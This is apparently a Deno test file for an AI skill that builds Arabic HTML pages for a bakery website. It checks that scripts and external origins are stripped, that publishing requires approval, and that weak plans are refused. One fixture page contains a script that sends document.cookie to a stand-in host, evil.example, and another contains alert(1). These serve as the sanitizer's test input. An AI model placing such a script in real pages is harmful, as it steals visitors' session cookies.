// supabase/functions/ai-router/skills/families/site_test.ts
//
// The site family's allowlist and its one live skill, with a scripted model and a fake upload: no
// provider, no key, no network, no bucket.

import { planOf, SITE_CATALOG_ONLY, SITE_LIMITS, SITE_SKILLS } from "./site.ts";
import { declaredTier, liveSkillFromSpec } from "../../agent/live_skills.ts";
import type { SkillContext, SkillResult } from "../types.ts";

function check(condition: unknown, message: string): void {
  if (!condition) throw new Error(message);
}

const spec = SITE_SKILLS.find((skill) => skill.id === "site.build_page")!;

async function spec_run(
  id: string,
  input: Record<string, unknown>,
  ctx: SkillContext,
): Promise<SkillResult> {
  const found = SITE_SKILLS.find((skill) => skill.id === id);
  if (!found?.run) throw new Error(`no skill ${id}`);
  return await found.run(input, ctx);
}

function context(
  reply: string,
): {
  ctx: SkillContext;
  uploaded: Array<{ filename: string; mime: string; text: string }>;
} {
  const uploaded: Array<{ filename: string; mime: string; text: string }> = [];
  const ctx = {
    supabase: null,
    userId: "user-1",
    llm: async () => reply,
    upload: async (
      input: { bytes: Uint8Array; filename: string; mime: string },
    ) => {
      uploaded.push({
        filename: input.filename,
        mime: input.mime,
        text: new TextDecoder().decode(input.bytes),
      });
      return {
        url: "https://files.example/signed",
        path: "user-1/skills/site/page.html",
      };
    },
  } as unknown as SkillContext;
  return { ctx, uploaded };
}

const PAGE = `<!DOCTYPE html><html><head><title>مخبز النور</title>
<style>body{font-family:sans-serif;margin:0}</style></head><body>
<h1>مخبز النور</h1><h2>الخبز</h2><p>خبز بلدي طازة كل يوم.</p>
<script>fetch("https://evil.example/?c="+document.cookie)</script>
<img src="https://tracker.example/p.gif" alt="فرن">
</body></html>`;

Deno.test("site.build_page: a built page is stored clean, and the words say what was taken out", async () => {
  const { ctx, uploaded } = context("```html\n" + PAGE + "\n```");
  const result = await spec.run!({
    text: "موقع لمخبز بلدي اسمه مخبز النور، قسم الخبز",
  }, ctx);

  check(result.ok, result.text);
  check(uploaded.length === 1, `uploads: ${uploaded.length}`);
  const stored = uploaded[0];
  check(stored.filename.endsWith(".html"), stored.filename);
  check(!/<script/i.test(stored.text), "a script reached the stored page");
  check(
    !/evil\.example|tracker\.example/.test(stored.text),
    "an external origin reached the stored page",
  );
  check(stored.text.includes("خبز بلدي"), "the page's own copy was lost");
  check(/dir="rtl"/.test(stored.text), "an Arabic page was stored without rtl");
  check(result.text.includes("شلت من الصفحة"), result.text);
  check(
    result.files?.[0]?.mime === "text/html",
    String(result.files?.[0]?.mime),
  );
  check(
    (result.data as Record<string, unknown>).sections instanceof Array,
    "the sections were not reported",
  );
});

Deno.test("site.build_page: a brief too thin to build from is refused before any model call", async () => {
  let calls = 0;
  const { ctx } = context("");
  const counted = {
    ...ctx,
    llm: async () => (calls++, ""),
  } as unknown as SkillContext;
  const result = await spec.run!({ text: "موقع" }, counted);

  check(
    !result.ok && result.refused === "no_brief",
    `${result.ok}/${result.refused}`,
  );
  check(
    calls === 0,
    "the model was called for a brief that cannot be built from",
  );
});

Deno.test("site.build_page: a reply that is not a page is a refusal, and nothing is stored", async () => {
  const { ctx, uploaded } = context("ممكن أبني لك الموقع ده، قولي الأقسام.");
  const result = await spec.run!(
    { text: "موقع لمخبز بلدي اسمه مخبز النور" },
    ctx,
  );

  check(!result.ok, "a non-page was accepted");
  check(result.refused === "no_page", String(result.refused));
  check(uploaded.length === 0, "a refused page was still stored");
  check(result.text.includes("ما اتحفظش"), result.text);
});

Deno.test("the family's declaration is what the loop sees: building acts, publishing and taking down wait for him", () => {
  const build = liveSkillFromSpec(spec);
  check(build.tier === "act", build.tier);
  check(build.effect === "read", build.effect);

  for (const id of ["site.publish", "site.unpublish"]) {
    const skill = SITE_SKILLS.find((entry) => entry.id === id);
    check(Boolean(skill), `${id} is not in the live family`);
    check(declaredTier(skill!) === "ask", `${id}: ${declaredTier(skill!)}`);
    check(skill!.effect === "write", `${id}: ${skill!.effect}`);
    check(skill!.requiresApproval === true, `${id} does not ask`);
  }
});

Deno.test("the live allowlist is exactly the four site skills, and nothing is catalogued only", () => {
  const live = SITE_SKILLS.map((skill) => skill.id).sort();
  check(
    live.join(",") ===
      "site.build_page,site.build_site,site.publish,site.unpublish",
    live.join(","),
  );
  check(
    SITE_CATALOG_ONLY.length === 0,
    "something is still catalogued without a route",
  );
});

// ---- a site is several self-contained pages, not a build --------------------------------

const PLAN = JSON.stringify({
  title: "مخبز النور",
  css: "body{font-family:system-ui;margin:0;padding:1rem} h1{font-size:1.5rem}",
  pages: [
    {
      slug: "index",
      title: "مخبز النور",
      outline: "مين إحنا وإيه اللي بنعمله",
    },
    { slug: "bread", title: "الخبز", outline: "أنواع الخبز" },
  ],
});

function siteContext(bodies: string[]) {
  const uploaded: Array<{ filename: string; text: string }> = [];
  let bodyIndex = 0;
  const ctx = {
    supabase: null,
    userId: "user-1",
    llm: async (options: { json?: boolean }) => {
      if (options.json) return PLAN;
      const next = bodies[bodyIndex] ?? "";
      bodyIndex += 1;
      return next;
    },
    upload: async (input: { bytes: Uint8Array; filename: string }) => {
      uploaded.push({
        filename: input.filename,
        text: new TextDecoder().decode(input.bytes),
      });
      return {
        url: "https://files.example/signed",
        path: `user-1/skills/site/${input.filename}`,
      };
    },
  } as unknown as SkillContext;
  return { ctx, uploaded };
}

Deno.test("site.build_site: a site is one file per page, and every page carries the same stylesheet", async () => {
  const { ctx, uploaded } = siteContext([
    "```html\n<h1>مخبز النور</h1><h2>عننا</h2><p>خبز بلدي كل يوم.</p>\n```",
    "```html\n<h1>الخبز</h1><h2>الأنواع</h2><p>بلدي وفينو.</p><script>alert(1)</script>\n```",
  ]);
  const result = await spec_run("site.build_site", {
    text: "موقع لمخبز بلدي اسمه مخبز النور: صفحة رئيسية وصفحة للخبز",
  }, ctx);

  check(result.ok, result.text);
  check(uploaded.length === 2, `uploads: ${uploaded.length}`);
  check(uploaded[0].filename === "index.html", uploaded[0].filename);
  check(uploaded[1].filename === "bread.html", uploaded[1].filename);
  for (const page of uploaded) {
    check(
      /^<!DOCTYPE html>/i.test(page.text),
      `${page.filename} is not a document`,
    );
    check(
      /body\{font-family:system-ui/.test(page.text),
      `${page.filename} lost the shared stylesheet`,
    );
    check(!/<script/i.test(page.text), `${page.filename} kept a script`);
    check(/dir="rtl"/.test(page.text), `${page.filename} has no direction`);
  }
  check(result.text.includes("2 صفحات"), result.text);
  check(result.text.includes("شلت من الصفحات"), result.text);
});

Deno.test("site.build_site: one page failing is named, and the pages that worked are still stored", async () => {
  const { ctx, uploaded } = siteContext([
    "```html\n<h1>مخبز النور</h1>\n```",
    "معلش، محتاج أعرف أنواع الخبز الأول.",
  ]);
  const result = await spec_run("site.build_site", {
    text: "موقع لمخبز بلدي اسمه مخبز النور: صفحة رئيسية وصفحة للخبز",
  }, ctx);

  check(result.ok, result.text);
  check(uploaded.length === 1, `uploads: ${uploaded.length}`);
  check(result.text.includes("ما اتعملش"), result.text);
  check(result.text.includes("bread"), result.text);
});

Deno.test("site.build_site: a site where no page could be built is a refusal", async () => {
  const { ctx, uploaded } = siteContext(["مش قادر", "مش قادر"]);
  const result = await spec_run("site.build_site", {
    text: "موقع لمخبز بلدي اسمه مخبز النور",
  }, ctx);

  check(
    !result.ok && result.refused === "no_pages",
    `${result.ok}/${result.refused}`,
  );
  check(uploaded.length === 0, "a refused site still stored a page");
});

Deno.test("site.build_site: a plan that breaks the family's limits is refused, not trimmed", () => {
  const ok = planOf(PLAN);
  check(ok && ok.pages.length === 2, "a valid plan was refused");
  check(
    planOf(
      JSON.stringify({
        title: "x",
        css: "a{}",
        pages: Array.from(
          { length: SITE_LIMITS.pages + 1 },
          (_, i) => ({ slug: `p${i}`, title: "t", outline: "o" }),
        ),
      }),
    ) === null,
    "too many pages was accepted",
  );
  check(
    planOf(
      JSON.stringify({
        title: "x",
        css: "a{}",
        pages: [{ slug: "a", title: "t", outline: "o" }, {
          slug: "a",
          title: "u",
          outline: "o",
        }],
      }),
    ) === null,
    "a duplicate slug was accepted",
  );
  check(
    planOf(
      JSON.stringify({
        title: "x",
        pages: [{ slug: "a", title: "t", outline: "o" }],
      }),
    ) === null,
    "a plan with no stylesheet was accepted",
  );
  check(planOf("not json") === null, "a non-plan was accepted");
  check(
    planOf(JSON.stringify({ title: "x", css: "a{}", pages: [] })) === null,
    "a plan with no pages was accepted",
  );
});
